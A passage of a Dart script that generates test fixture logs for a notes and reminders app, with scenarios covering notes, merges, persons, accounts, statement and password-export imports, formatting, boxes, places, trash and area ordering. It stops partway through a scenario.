/// Writes the fixture corpus the desktop core is tested against.
///
///     dart run tool/gen_fixtures.dart ../../desktop/fixtures
///
/// Every scenario fills an in-memory store with a fixed signing key, a
/// fixed clock and counted ids, and writes its log (`log.jsonl`, one
/// entry per line in log order) and what the core reads from it
/// (`expected.json`). The desktop core loads each log into its own store
/// and must read the same. The Routine scenario adds what the alarm plan,
/// the Missed Summary, the Nudge and the Agenda come to at a few held
/// moments (`alarms.json`), on a European wall clock; the Frog scenario
/// what its lists and the Agenda's "Eat a frog" come to (`frogs.json`);
/// the Tally scenario its fields, entries and charts, when its Check
/// fields were ticked, with the units converted, shown and read
/// (`tallies.json`); the Session scenario its
/// pools, picks and what is Done (`sessions.json`); the Checklist
/// scenario its Lines, what goes back into a plain Note's text, lines of
/// text read as Lines and the keys that place them, and with a Routine
/// the Lines checked for each Occurrence and the Checklists on today's
/// Agenda (`checklists.json`); the
/// Shopping List scenario its Lines at moments around the days they come
/// back (`shopping.json`); the History scenario each Routine's history at
/// held moments with this Device's settings (`history.json`); the Not
/// today scenario what is skipped and moved, the Agenda, the alarms, the
/// Missed Summary and the histories at held moments (`not_today.json`);
/// the quiet day scenario the quiet days read and at held moments the
/// alarms, Heads-ups, Nudge, Missed Summary and histories
/// (`quiet_day.json`); the Ring scenario each Routine's Ring and the
/// sound each alarm names (`rings.json`). A scenario with photos and voice recordings writes their bytes as the
/// store keeps them, under `photos/<hash>` and `audio/<hash>`. Next to
/// them: the store's schema, a signed entry with awkward text, the
/// question-mark scatter, RRULEs with their Occurrences and the
/// instants of daylight-saving days (`schedules.json`), and Routines
/// and Reminders as calendar files and by name (`ics.json`).
library;

import 'dart:convert';
import 'dart:io';
import 'dart:typed_data';

import 'package:archive/archive.dart';
import 'package:axt_protocol/axt_protocol.dart';
import 'package:crypto/crypto.dart';
import 'package:image/image.dart' as img;
import 'package:oldbrainfix_core/oldbrainfix_core.dart';
import 'package:oldbrainfix_core/src/axt_types.dart';
import 'package:sqlite3/sqlite3.dart';

/// The writer's fixed key seed: bytes 1 to 32.
final _seed = Uint8List.fromList(List<int>.generate(32, (i) => 1 + i));

/// A clock that starts at a fixed moment and moves one second per read,
/// unless it is held still for reading the results.
late DateTime _tick;
DateTime? _held;
DateTime _clock() => _held ?? (_tick = _tick.add(const Duration(seconds: 1)));

typedef Scenario = ({String name, String about, void Function(Store) build});

/// The wall clock of Central Europe, which Europe/Berlin keeps since
/// 1996: summer time (+2) from the last Sunday of March 01:00 UTC to the
/// last Sunday of October 01:00 UTC, winter time (+1) around it.
DateTime _europe(DateTime utc) {
  DateTime lastSunday(int year, int month) {
    final last = DateTime.utc(year, month + 1, 0);
    return DateTime.utc(year, month, last.day - last.weekday % 7, 1);
  }

  final u = utc.toUtc();
  final summer =
      !u.isBefore(lastSunday(u.year, 3)) && u.isBefore(lastSunday(u.year, 10));
  final wall = u.add(Duration(hours: summer ? 2 : 1));
  return DateTime.utc(
    wall.year,
    wall.month,
    wall.day,
    wall.hour,
    wall.minute,
    wall.second,
    wall.millisecond,
  );
}

ClockTime _at(int hour, [int minute = 0]) => ClockTime(hour, minute);

final _scenarios = <Scenario>[
  (
    name: 'notes',
    about:
        'Notes of every Importance; a text fixed in place; an edit dated '
        'back that loses to the text before it; two texts half a '
        'millisecond apart written in reverse order; text with quotes, '
        'backslashes, control characters, umlauts and an emoji.',
    build: (store) {
      final notes = Notes(store);
      final a = notes.capture('Buy more sauce');
      notes.setImportance(a.id, Importance.important);
      final b = notes.capture('nees mor sauce');
      notes.edit(b.id, 'Needs more sauce');
      final c = notes.capture('Maybe paint the shed');
      notes.setImportance(c.id, Importance.unimportant);
      notes.setImportance(c.id, Importance.normal);
      notes.setImportance(c.id, Importance.unimportant);
      final d = notes.capture('First text');
      store.append(
        d.id,
        NoteKeys.text,
        'Dated back',
        date: DateTime.utc(2025, 12, 31),
      );
      final e = notes.capture('Sub-millisecond');
      store.append(
        e.id,
        NoteKeys.text,
        'Half a millisecond later',
        date: DateTime.utc(2026, 1, 2, 9, 0, 0, 0, 500),
      );
      store.append(
        e.id,
        NoteKeys.text,
        'Earlier, written later',
        date: DateTime.utc(2026, 1, 2, 9),
      );
      notes.capture(_awkward);
    },
  ),
  (
    name: 'sections',
    about:
        'Amends; a chain of Merges where the merged Note had an Amend of '
        'its own; two Notes merged into each other, kept under the lower '
        'id; a Merge into a Note this Device does not hold. Capture '
        'Contexts on the Notes and Amends: locations in a Named Place, in '
        'the smaller of two, in none and in one deleted, source apps, '
        'calendar events and Bluetooth devices, and garbled values of '
        'each; an Amend edited after them.',
    build: (store) {
      final notes = Notes(store);
      final a = notes.capture('Dentist on Tuesday');
      final moved = notes.amend(a.id, 'Moved to Wednesday');
      final b = notes.capture('Ask about the crown');
      notes.amend(b.id, 'Bring the old X-ray');
      final c = notes.capture('Dentist number');
      notes.merge(b.id, a.id);
      notes.merge(a.id, c.id);
      final called = notes.amend(c.id, 'Called, all set');
      final x = notes.capture('Loop one');
      final y = notes.capture('Loop two');
      store.append(y.id, NoteKeys.merged, x.id);
      store.append(x.id, NoteKeys.merged, y.id);
      final z = notes.capture('Merged into a stranger');
      store.append(z.id, NoteKeys.merged, 'note:elsewhere');
      _captureContexts(
        store,
        [a.id, moved.id, b.id, c.id, called.id],
        [x.id, y.id, z.id],
      );
      notes.editSection(moved.id, 'Moved to Thursday');
    },
  ),
  (
    name: 'merge-kinds',
    about:
        'Merge by Kind (obf-1236): which Notes may merge into which, Plain '
        'Notes of two formats, Checklists and Shopping Lists in an Area, '
        'Logins of one account and of two, a Tally and a Session; a '
        'Checklist merged into another, its Lines moved with their group '
        'and check, a Line added to it after and the Merge undone; a '
        'Shopping List merged into another that has some of its names, '
        'open and struck, and undone; three lists merged in a chain and '
        'undone from the middle, two merged at once and undone; a Plain '
        'Note merged into a Checklist as Lines and undone, and one into a '
        'Shopping List, a struck name brought back (obf-1350); a Checklist '
        'with a group and a tick merged into a Shopping List and undone, a '
        'Shopping List into a Checklist and undone (obf-1351); Sections '
        'put in a text format and Code language of their own; parts split '
        'into Notes of their own from a plain Note in an Area, a formatted '
        'one with a box ticked and text of more than one byte before it, '
        'an Amend in code, a merged Note and a Note Hidden from AI. '
        '`merge_kinds.json` holds what was read after each step.',
    build: _mergeKinds,
  ),
  (
    name: 'persons',
    about:
        'The Person kind (obf-1241): "Anna Schmidt" made a Person and '
        'offered the Area People, its name parts, company, role, website, '
        'a birthday with its year, phones, emails and postal addresses set '
        'with blanks, lines without their value and the same twice; "Ben" '
        'made one with a birthday on 29 February without a year, then no '
        'more offered the Area; each birthday made a yearly all-day Routine '
        'on its Person (obf-1243); the Area People made with Anna filed into '
        'it; refused: a field of no line, a number of two lines, a day '
        'there is not and a photo the Note does not hold; values as no app '
        'writes them: phones that are no JSON, emails that are no list, '
        'addresses with an item that is no object and a part that is a '
        'number, birthdays of no day; Ben back to a Plain Note and made '
        'again, his fields with him; Anna\'s birthday Routine deleted and '
        'not made again for the same birthday, made anew for a new one, '
        'given a time that a further birthday keeps, and trashed with the '
        'birthday taken off; Ben\'s Occurrences in 2027 and 2028; "Met with" '
        '(obf-1244) a Tally holding "met" to Anna, "Carla" made a Person '
        'with hers, refused for a Plain Note and a name without words. '
        '`persons.json` holds what was read after each step, which Notes '
        'may merge and what search finds.',
    build: _persons,
  ),
  (
    name: 'person-join',
    about:
        'Joining two Persons (obf-1281): "Anna Schmidt" and "Anni" with '
        'names, Descriptions with a tag each, companies that differ, phones '
        'the same by their digits, an email, a postal address and a '
        'birthday only Anni has, a Reminder on Anni, a "met" Relation of a '
        'Tally to Anni, a Relation Anni holds and one Anna holds to Anni, '
        'and an app link to Anni in a formatted Note; Anni joined into Anna '
        'with the Name kept both, the Description left and the company '
        'right; then undone; then an exact copy of Anna joined with no '
        'pick. `person_join.json` holds what was read at each point.',
    build: _personJoin,
  ),
  (
    name: 'accounts',
    about:
        'The Account kind (obf-1245): "Giro" made an Account in EUR, '
        '"Tokyo trip" in JPY, "Kuwait" in KWD and "Old book" in EUR with a '
        'currency that is no code written over it; Transactions added with '
        'payee, category and text, one a transfer, two on one day, one with '
        'an older day added later, one with an emoji category and one with '
        'a fullwidth letter; one changed, one removed and brought back, one '
        'removed for good; refused: currencies that are no code, a Note made '
        'twice, a Checklist, a Transaction on a Plain Note, an amount beyond '
        '10^15 and a payee of two lines; values as no app writes them: '
        'amounts with a dot, leading zeros, minus zero and beyond 10^15, a '
        'day there is not, none at all and a Transaction of a Plain Note. '
        '`accounts.json` holds what was read after each step, the months of '
        'a range, the totals, the months of all of them added up for five days (obf-1283), amounts shown and read for each currency, the '
        'sums held at the 64-bit limits, the decimals of every currency and '
        'the currency of every region; then (obf-1363, under `bank`) two '
        'bank accounts "Anna Weber" holds, one named, IBAN, BIC and holder '
        'set on "Giro", "Kuwait" not Mine, a Transaction on the first and '
        'its currency given once, refusals, an IBAN and a Mine as no app '
        'writes them, what each Account then holds, the lists, the totals, '
        'searches by IBAN and IBANs kept, grouped and checked; then '
        '(obf-1379, under `card`) two cards added in Finances, one named, '
        'one named by its masked number, a card set on "Giro" and the first '
        'changed, refusals, card values as no app writes them, what each '
        'Account then holds of its card, searches by the last four digits '
        'and by the whole number, and numbers and expiries kept, masked, '
        'checked and read.',
    build: _accounts,
  ),
  (
    name: 'account-categories',
    about:
        'The person\'s categories and payee rules (obf-1246, ADR 0079): the '
        'starter set read, nothing written; "Pets" added; Food renamed '
        '"Groceries", back to "Food", which takes the name off, and Rent '
        'to "Rent", which writes nothing; refused: names empty, of two '
        'lines, built in, taken in another case and folding to "Transfer", '
        'in English and German; Save with "REWE " and Food learning a rule, '
        'with "Rewe" and food again writing nothing, with Bakery and a new '
        'category "Bread", with Market and FOOD, with Savings and Transfer; '
        'Food removed with its two rules; Bakery\'s rule removed; a '
        '`categories` value and rules as no app writes them; "Boat" added '
        'over them. `account_categories.json` holds after each step the '
        'list, the names shown in English and German, the rules, what '
        'payees, typed names and Add read as; then, read with the second '
        'Device of the writer paired as its own, its rule (`desk.jsonl`) '
        'and Ben\'s list and rules, later and counting for nothing '
        '(`ben.jsonl`), the same once more (`foreign`).',
    build: _accountCategories,
  ),
  (
    name: 'account-statements',
    about:
        'Importing bank statements (obf-1247, ADR 0080): Accounts "Giro" in '
        'EUR, "Checking" in USD and "Cash" in EUR, and a payee rule for '
        'REWE. Giro imports a camt.053.001.02 statement (a card payment, two '
        'equal coffees on one day, a salary with NOTPROVIDED, a direct debit '
        'known by its EndToEndId, a pending entry, a batch booking, one in '
        'dollars and a credit with only a value date and time), the same '
        'again, which adds nothing, and an overlapping camt.053.001.08 one '
        'with namespace prefixes; a CSV in UTF-8 with a byte order mark, '
        'its columns suggested and remembered; a CSV in Windows-1252 with a '
        'preamble, read by them, undone and imported again; a short CSV that '
        'asks again. Checking imports a CSV of commas, quoted thousands and '
        'slash dates month first; Cash a tab-separated one of slash dates '
        'day first, its columns chosen. XML that is no CAMT and a CSV of one '
        'column are no statement. Then (obf-1362, ADR 0090) Cash imports '
        'by an old value of its columns, and an Account "DKB" with two '
        'Transactions typed by hand imports a DKB CSV of two name columns, '
        'pending rows, Kundenreferenz and further columns (its text of two '
        'columns previewed), the next file overlapping it and a CAMT '
        'statement of details, and `read_transactions` reads it before and '
        'after "AI reads the bank details" is switched on. Then (obf-1362) '
        'search finds the Accounts by their Transactions\' payees, texts, '
        'references and bank details, with and without the details, DKB\'s '
        'own search finds its Transactions by every word, and `find_notes` '
        'and `read_transactions` with a search read the details only while '
        'the AI may; once more after an Account not Mine is added and a '
        'Transaction added, edited and removed, and with DKB Hidden from AI. '
        '`account_statements.json` holds each reading and import, the '
        'Accounts after, every input decoded (`inputs/`), amounts, days '
        'and stored columns as read, and what was searched (`search`).',
    build: _accountStatements,
  ),
  (
    name: 'person-cards',
    about:
        'People from vCard files (obf-1242): the cards of a vCard 2.1 file '
        'as a phone writes it and of a 3.0 file made Persons, which makes '
        'the Area for people "People"; then an Area "Zoo" with its icon, '
        'and the cards of a 4.0 file going into "People", first by name. '
        '`person_cards.json` holds where they went, the card of each '
        'Person and the vCard file of all of them.',
    build: _personCards,
  ),
  (
    name: 'formats',
    about:
        'Texts written with their format, plain; texts written before '
        'their format was recorded, one looking like a marked text; a Note '
        'and a Section in a format this version does not know, amended '
        'and merged into a plain Note; texts by the version of their '
        'structure, which only the last of these write out: 1 in plain, '
        '1 in a format not known, 2 with a key more, 2 without text, and '
        'one not a whole number.',
    build: (store) {
      final notes = Notes(store);
      final a = notes.capture('Plain milk');
      notes.edit(a.id, 'Plain oat milk');
      final b = notes.capture('Before the format');
      store.append(b.id, NoteKeys.text, 'Written before the format');
      store.append(b.id, NoteKeys.text, '{"format":"plain"}');
      final f = notes.capture('Formatted later');
      store.append(f.id, NoteKeys.text, _future);
      final s = notes.amend(f.id, 'Amended here');
      store.append(s.id, SectionKeys.text, _future);
      notes.merge(f.id, notes.capture('Plain host').id);
      final g = notes.capture('Formatted, standing alone');
      store.append(g.id, NoteKeys.text, _future);
      for (final value in _versioned) {
        store.append(notes.capture('Versioned').id, NoteKeys.text, value);
      }
    },
  ),
  (
    name: 'import',
    about:
        'Imports (ADR 0036): a folder into a new Area beside one of the '
        'same name: Markdown with a byte order mark, Windows line breaks '
        'and a box, titled by its first line; texts titled by their file '
        'names, one in Windows-1252, two of one date ordered by name as '
        'code points; a file in a subfolder of no date and one of a later '
        'date, dated now; an empty one; a hidden file, a photo, one with a '
        'zero byte and one too large, skipped; a folder of nothing usable, '
        'which makes no Area; a file of the folder again, into a third '
        'Area; four files of a folder picked, each keeping its path, the '
        'Area what was picked (obf-1078), and the earlier Import found by '
        'that and its paths only; of them one moved and one trashed, then '
        'filled in with them, one changed, one by a backslash path, and '
        'three new; and a fill-in of another folder, into a new Area.',
    build: (store) {
      final own = Places(store).addArea('From Notes').id;
      final imports = Imports(store);
      final folder = _importFolder();
      _imported = [
        imports.folder('From Notes', folder),
        imports.folder('From Notes', [folder[8], folder[9]]),
        imports.folder('From Notes', [folder[1]]),
      ];
      final picked = imports.folder('From Notes', [
        folder[0],
        folder[1],
        folder[2],
        folder[5],
      ], from: _importFrom);
      _imported.add(picked);
      final area = picked.areaId ?? '';
      final paths = [for (final f in folder) f.name];
      _earlier = [
        imports.earlier(ImportSourceKind.folder, _importFrom, paths),
        imports.earlier(ImportSourceKind.folder, _importOther, paths),
        imports.earlier(ImportSourceKind.keep, _importFrom, paths),
      ];
      final notes = Notes(store);
      String withPath(String path) => notes
          .inside(area)
          .firstWhere((n) => store.current(n.id, ImportKeys.source) == path)
          .id;
      notes.file(withPath('dentist.txt'), own);
      notes.trash(withPath('Müller.txt'));
      final shopping = folder[0];
      final ideas = folder[5];
      _imported.add(
        imports.folder(
          'From Notes',
          [
            ImportFile(
              shopping.name,
              shopping.modified,
              Uint8List.fromList(utf8.encode('# Shopping\nchanged')),
            ),
            folder[1],
            folder[2],
            folder[3],
            folder[4],
            ImportFile(
              ideas.name.replaceAll('/', r'\'),
              ideas.modified,
              ideas.bytes,
            ),
            folder[6],
          ],
          from: _importFrom,
          fillIn: area,
        ),
      );
      _earlier.add(
        imports.earlier(ImportSourceKind.folder, _importFrom, paths),
      );
      _imported.add(
        imports.folder(
          'From Notes',
          [folder[3]],
          from: _importOther,
          fillIn: area,
        ),
      );
    },
  ),
  (
    name: 'import-formats',
    about:
        'An Import of documents of other tools (#348, ADR 0036): AsciiDoc, '
        'Org, reStructuredText and HTML, each with parts the Markdown subset '
        'has and parts it lacks, kept as written, an include, a script, a '
        'style and an image among them; a page whose title is its file\'s '
        'name; extensions in capitals and of every kind; a Markdown file '
        'beside them and a file of another kind, skipped.',
    build: (store) {
      _imported = [
        Imports(store).folder('From Documents', [
          for (final (name, at, text) in _documents)
            ImportFile(name, at, _bytesOf(text)),
        ]),
      ];
    },
  ),
  (
    name: 'keep',
    about:
        'The import from Google Keep (ADR 0036): a Takeout of a note with a '
        'title, a tag in its text and labels, one of them already a tag '
        'there, one with a space and one of digits, a photo, one named '
        '.jpeg and held as .jpg, one missing and a voice recording; a list '
        'with a Line checked, dated when the note last changed, starting off '
        'the Agenda; an archived '
        'note without a time of making; a note in the trash, one that is '
        'no JSON, its .html twin, Labels.txt and a note of another product '
        'outside the Keep folder; each Note keeps its path, the Area the zip '
        'picked (obf-1078).',
    build: (store) {
      _imported = [
        Imports(store).keep(
          'From Google Keep',
          _keepTakeout(),
          from: 'content://downloads/takeout.zip',
        ),
      ];
    },
  ),
  (
    name: 'passwords',
    about:
        'An Import of passwords (obf-1199, ADR 0036): a CSV export each of '
        'Chrome, Firefox, Apple Passwords, Bitwarden, KeePassXC and KeePass '
        '2, with a byte order mark, quoted fields holding commas, quotes '
        'and line breaks, an Android app, several '
        'addresses, one-time codes, a group, Bitwarden\'s own fields and '
        'notes, a row of neither password nor address and a password over '
        'two lines, skipped; a file that is no export, which makes no Area; '
        'and the Area of the first Import made one for passwords.',
    build: (store) {
      final imports = Imports(store);
      _imported = [
        for (final (name, text) in _passwordExports)
          imports.passwords(
            'From ${name.substring(0, name.lastIndexOf('.'))}',
            ImportFile(name, null, _bytesOf(text)),
          ),
      ];
      if (_imported.first.areaId case final area?) {
        Logins(store).makePasswordsAreaOf(area);
      }
    },
  ),
  (
    name: 'markdown',
    about:
        'Formatted texts: one captured so and edited, a plain one formatted '
        'at an edit that stays formatted when edited as plain, one '
        'formatted as it is, an Amend formatted, a Photo Text read out '
        'into it escaped under its header (obf-1234), a formatted Note made a Checklist and back, '
        'a plain text holding marks, searched as written, a table '
        'whose cell was set, written anew; a script captured as code, its '
        'glyph no box, that stays code when edited as formatted, a '
        'formatted text set to code, and a plain one set to code and back '
        '(#213).',
    build: (store) {
      final notes = Notes(store);
      const markdown = TextFormats.markdown;
      notes.capture('Plain stars ** stay');
      final shop = notes.capture(
        '# Shopping\n- **milk** `#code` #real',
        format: markdown,
      );
      notes.edit(shop.id, '# Shopping\n- **oat milk** `#code` #real');
      final call = notes.capture('Call mum');
      notes.edit(call.id, 'Call **mum**', format: markdown);
      notes.edit(call.id, 'Call **mum** later', format: TextFormats.plain);
      final eggs = notes.capture('- eggs\n- ~~bread~~');
      notes.setFormat(eggs.id, markdown);
      notes.amend(shop.id, '> ~~old~~ *new*', format: markdown);
      notes.setPhotoText(
        shop.id,
        notes.addPhoto(shop.id, _photo(61)),
        '2*3 [x] _y_',
      );
      final packing = notes.capture(
        '**Packing**\n- socks\n  - wool',
        format: markdown,
      );
      Checklists(store).make(packing.id);
      Checklists(store).toPlain(packing.id);
      final table = notes.capture(
        'Item | Qty\n:-|-:\n**Milk** | 2',
        format: markdown,
      );
      notes.edit(
        table.id,
        MarkdownTables.setCell(table.text, 0, 1, 1, '3 | 4').text,
      );
      const code = TextFormats.code;
      final script = notes.capture(
        '#!/bin/sh\n# ☐ no box\necho "#tag"',
        format: code,
      );
      notes.edit(
        script.id,
        '#!/bin/sh\n# ☐ no box\necho "#tag **x**"',
        format: markdown,
      );
      final pasted = notes.capture('# comment\nls -l');
      notes.setFormat(pasted.id, markdown);
      notes.setFormat(pasted.id, code);
      final back = notes.capture('int x;\nx = 1; ☐');
      notes.setFormat(back.id, code);
      notes.setFormat(back.id, TextFormats.plain);
    },
  ),
  (
    name: 'boxes',
    about:
        'Boxes in texts (ADR 0035): a capture whose glyphs become boxes, '
        'mid-word and with a selector, one joined into another emoji left '
        'as it is; ticks, one ticked back, one dated back, and ticks of '
        'another shape; an edit that takes a ticked box out, adds one and '
        'copies one, whose copy gets an id of its own; a formatted Note '
        'whose code and link address keep their glyphs and whose table '
        'cell is ticked; an Amend and a Note merged in, each ticked; a '
        'Photo Text read out into it (obf-1234).',
    build: (store) {
      final notes = Notes(store);
      final boxes = Boxes(store);
      final trip = notes.capture(
        'Trip a☐passport\n✅\uFE0F tickets ❌ visa ✅\u200D🔥',
      );
      final [passport, tickets, visa] = trip.boxes;
      boxes.tick(trip.id, passport.id, BoxState.done);
      boxes.tick(trip.id, tickets.id, BoxState.failed);
      boxes.tick(trip.id, tickets.id, BoxState.done);
      boxes.tick(trip.id, visa.id, BoxState.done);
      store.append(
        trip.id,
        BoxKeys.tick(visa.id),
        'open',
        date: DateTime.utc(2025, 12, 31),
      );
      store.append(trip.id, 'box@', 'done');
      store.append(trip.id, '${BoxKeys.tick(visa.id)}x', 'failed');
      store.append(trip.id, BoxKeys.tick(passport.id), 'Done');
      final text = notes.byId(trip.id)!.text;
      notes.edit(
        trip.id,
        '${text.substring(0, visa.sourceStart)}\n☐ charger '
        '${text.substring(passport.sourceStart, passport.sourceEnd)}',
      );
      final copy = notes.byId(trip.id)!.boxes.last;
      boxes.tick(trip.id, copy.id, BoxState.failed);
      final list = notes.capture(
        '- ☐ a `☐` [☐ b](https://x.org/☐)\n\n| ☐ c | d |\n| --- | --- |',
        format: TextFormats.markdown,
      );
      boxes.tick(list.id, list.boxes.last.id, BoxState.done);
      final insurance = notes.amend(trip.id, '☐ insurance');
      boxes.tick(insurance.id, insurance.boxes.single.id, BoxState.failed);
      final shoes = notes.capture('☐ shoes');
      boxes.tick(shoes.id, shoes.boxes.single.id, BoxState.done);
      notes.merge(shoes.id, trip.id);
      boxes.tick(shoes.id, shoes.boxes.single.id, BoxState.open);
      notes.setPhotoText(
        trip.id,
        notes.addPhoto(trip.id, _photo(62)),
        '❌ from a photo',
      );
    },
  ),
  (
    name: 'place-merge',
    about:
        'Areas and Topics of one name (obf-1221): "Garden" with its Topic '
        '"Beds" and a Note in it; "garden " as it may arrive from '
        'elsewhere, Hidden from AI, with the Topics " BEDS" and "Tools", a '
        'Note in each, one in the Area and one in the trash; "Club" and '
        '"club" both shared and "CLUB" not; "Vault", taken as locked, and '
        '"vault"; in "Work" the Topics "Calls" and "calls". '
        '`place_merge.json` holds the Area taken as locked, what Grooming '
        'finds of one name before and after Do it merged each it may, with '
        'the length of the log each read was made at, and each merge as '
        'the place gone and the one kept.',
    build: (store) {
      final places = Places(store);
      final notes = Notes(store);
      final garden = places.addArea('Garden').id;
      final beds = places.addTopic(garden, 'Beds').id;
      notes.capture('Roses', place: beds);
      final arrived = _arrivedArea(store, 'garden ');
      final theirBeds = _arrivedTopic(store, arrived, ' BEDS');
      final tools = places.addTopic(arrived, 'Tools').id;
      notes.capture('Tulips', place: theirBeds);
      notes.capture('Spade', place: tools);
      notes.capture('Seeds', place: arrived);
      notes.trash(notes.capture('Old plan', place: arrived).id);
      store.setHiddenFromAi(arrived, true);
      store.share(places.addArea('Club').id);
      store.share(_arrivedArea(store, 'club'));
      _arrivedArea(store, 'CLUB');
      final vault = places.addArea('Vault').id;
      _arrivedArea(store, 'vault');
      _placeMergeLocked = vault;
      final work = places.addArea('Work').id;
      places.addTopic(work, 'Calls');
      _arrivedTopic(store, work, 'calls');
      void read() => _placeMergeReads.add({
        'entries': store.allEntries().length,
        'groups': _sameNamesOf(store),
      });
      read();
      final groups =
          Grooming(store).search(wallClock: _europe, locked: {vault}) ??
          (throw StateError('stopped'));
      for (final group in groups) {
        if (group case SameName(:final other, :final keep, mergeable: true)) {
          places.mergePlace(other, keep);
          _placeMergeDone.add([other, keep]);
        }
      }
      read();
    },
  ),
  (
    name: 'places',
    about:
        'The whole Starter Set planted, one starter Area renamed; an Area '
        'of the user with a colour and an icon and a Topic; Notes filed '
        'into Areas and Topics; a Note whose Topic vanished falls back to '
        'Unsorted; a deleted Area takes its Topics with it.',
    build: (store) {
      final places = Places(store);
      final notes = Notes(store);
      places.plantStarterSet({
        for (final area in starterSet) ...{
          area.slug,
          for (final topic in area.topics) topic.slug,
        },
      });
      final car = places.areas().firstWhere((a) => a.starter == 'car');
      places.rename(car.id, 'Bike');
      final kids = places.addArea('Kids');
      places.setColour(kids.id, '6A1B9A');
      places.setIcon(kids.id, 'kids');
      final school = places.addTopic(kids.id, 'School');
      final household = places.areas().firstWhere(
        (a) => a.starter == 'household',
      );
      final kitchen = places
          .topics(household.id)
          .firstWhere((t) => t.starter == 'kitchen');
      notes.capture('Descale the kettle', place: kitchen.id);
      notes.capture('Sort the cellar', place: household.id);
      notes.capture('Parents evening', place: school.id);
      notes.capture('New tyres', place: car.id);
      final lost = notes.capture('Where did this go?', place: school.id);
      store.append(school.id, PlaceKeys.type, null);
      notes.capture('Still Unsorted');
      final gone = places.addArea('Gone');
      places.addTopic(gone.id, 'Gone too');
      places.deleteArea(gone.id, NotesGo.unsorted);
      notes.setImportance(lost.id, Importance.important);
    },
  ),
  (
    name: 'topic-icons',
    about:
        'Topics with an icon (obf-1156): one given an icon and renamed, '
        'which keeps it; one whose icon was cleared again; one without; '
        'their Area with its own colour and icon, and a Note in the Topic '
        'with the icon.',
    build: (store) {
      final places = Places(store);
      final home = places.addArea('Home');
      places.setColour(home.id, 'F06292');
      places.setIcon(home.id, 'family');
      final post = places.addTopic(home.id, 'Post');
      places.setTopicIcon(post.id, 'mail');
      places.rename(post.id, 'Letters');
      final bills = places.addTopic(home.id, 'Bills');
      places.setTopicIcon(bills.id, 'receipt');
      places.setTopicIcon(bills.id, null);
      places.addTopic(home.id, 'Attic');
      Notes(store).capture('Pay the rent', place: post.id);
    },
  ),
  (
    name: 'trash',
    about:
        'A Note in the trash; one trashed and restored; one trashed long '
        'enough ago to be past restoring; a merged Note whose target is '
        'in the trash. Sections deleted from their ⋮ (obf-1349): an Amend '
        'in the trash, one deleted and restored, one deleted long enough '
        'ago to be past restoring, and a merged Note deleted as its '
        'Section, its Merge undone.',
    build: (store) {
      final notes = Notes(store);
      final a = notes.capture('Old shopping list');
      notes.trash(a.id);
      final b = notes.capture('Not so old after all');
      notes.trash(b.id);
      notes.restore(b.id);
      final c = notes.capture('Long gone');
      store.append(
        c.id,
        NoteKeys.trashed,
        DateTime.utc(2025, 11, 1).toIso8601String(),
      );
      final d = notes.capture('Into the bin with the other');
      final e = notes.capture('The other');
      notes.merge(d.id, e.id);
      notes.trash(e.id);
      final f = notes.capture('Plumber on Monday');
      final gone = notes.amend(f.id, 'Bring the key');
      notes.deleteSection(gone.id);
      final back = notes.amend(f.id, 'Ring twice');
      notes.deleteSection(back.id);
      notes.restoreSection(back.id);
      final old = notes.amend(f.id, 'Paid in cash');
      store.append(
        old.id,
        SectionKeys.trashed,
        DateTime.utc(2025, 11, 1).toIso8601String(),
      );
      final g = notes.capture('Plumber number');
      notes.merge(g.id, f.id);
      Routines(store).trashMergedNote(g.id);
    },
  ),
  (
    name: 'done-trash',
    about:
        'Done with "Move a Note to the Trash when its one-time Reminder is '
        'done" (#211): a plain Note\'s one-time Reminder checked off with '
        'the setting off, with a value no app writes and on, moving the '
        'Note to the trash with it; with it on, a Routine, a Note with a '
        'Reminder and a Routine, a Checklist\'s and a Tally\'s Reminder '
        'checked off and staying; the setting switched off again.',
    build: (store) {
      final notes = Notes(store);
      final routines = Routines(store);
      final once = Schedule(start: Day(2026, 1, 1), times: [_at(8)]);
      final daily = Schedule(
        start: Day(2026, 1, 1),
        times: [_at(8)],
        rule: Recurrence(frequency: Frequency.daily),
      );
      final eight = Occurrence(Day(2026, 1, 1), _at(8));
      Routine reminder(String text) =>
          routines.spawn(notes.capture(text).id, once);
      routines.checkOff(reminder('Dentist').id, eight);
      store.append(
        PersonSettingKeys.entity,
        PersonSettingKeys.trashDoneReminder,
        'yes',
      );
      routines.checkOff(reminder('Post the letter').id, eight);
      store.trashesDoneReminder = true;
      routines.checkOff(reminder('Call the plumber').id, eight);
      routines.checkOff(
        routines.spawn(notes.capture('Pills').id, daily).id,
        eight,
      );
      final passport = reminder('Passport');
      routines.spawn(passport.noteId, daily);
      routines.checkOff(passport.id, eight);
      final packing = reminder('Packing');
      Checklists(store).make(packing.noteId);
      routines.checkOff(packing.id, eight);
      final gym = reminder('Gym');
      Tallies(store).addField(gym.noteId, name: 'Push-ups', unit: 'times');
      routines.checkOff(gym.id, eight);
      store.trashesDoneReminder = false;
      routines.checkOff(reminder('Water the plants').id, eight);
    },
  ),
  (
    name: 'features',
    about:
        'Simple or Advanced (#197): never chosen with Notes, read as '
        'Advanced; Simple chosen, and chosen again, which writes nothing; a '
        'value no app writes, read as Advanced; Simple again, then '
        'Advanced, and Advanced again, which writes nothing. '
        '`features.json` holds what each length of the log reads as.',
    build: (store) {
      void read() => _featureReads.add({
        'entries': store.allEntries().length,
        'advanced': store.advanced,
      });
      Notes(store).capture('Milk');
      read();
      store.advanced = false;
      read();
      store.advanced = false;
      read();
      store.append(
        PersonSettingKeys.entity,
        PersonSettingKeys.features,
        'easy',
      );
      read();
      store.advanced = false;
      read();
      store.advanced = true;
      read();
      store.advanced = true;
      read();
    },
  ),
  (
    name: 'area-order',
    about:
        'The person\'s own order of the Areas (#280): by name with no order; '
        'one moved to the front, and there again, which writes nothing; a '
        'new Area going to the end, then two more, "～" and "😀", missing '
        'from the order by name; one moved past the end; an order naming '
        'only some, with an id that is no Area; a stored order with an id '
        'that is no Area, a Topic, a number, null and a repeat; values no '
        'app writes; an order dated back that loses; one moved on the '
        'Areas by name; an Area deleted, its Note back to Unsorted; a '
        'starter Area moved to the front and shared under a new id, keeping '
        'its place. '
        '`area_order.json` holds the Areas in order after each length of '
        'the log.',
    build: (store) {
      final places = Places(store);
      void read() => _areaOrderReads.add({
        'entries': store.allEntries().length,
        'areas': [for (final area in store.areasInOrder()) area.id],
      });
      void order(String value, {DateTime? date}) => store.append(
        PersonSettingKeys.entity,
        PersonSettingKeys.areaOrder,
        value,
        date: date,
      );
      final work = places.addArea('Work').id;
      final home = places.addArea('Home').id;
      final car = places.addArea('Car').id;
      Notes(store).capture('Timesheet', place: work);
      read();
      store.moveArea(work, 0);
      read();
      store.moveArea(work, 0);
      read();
      places.addArea('Garden');
      read();
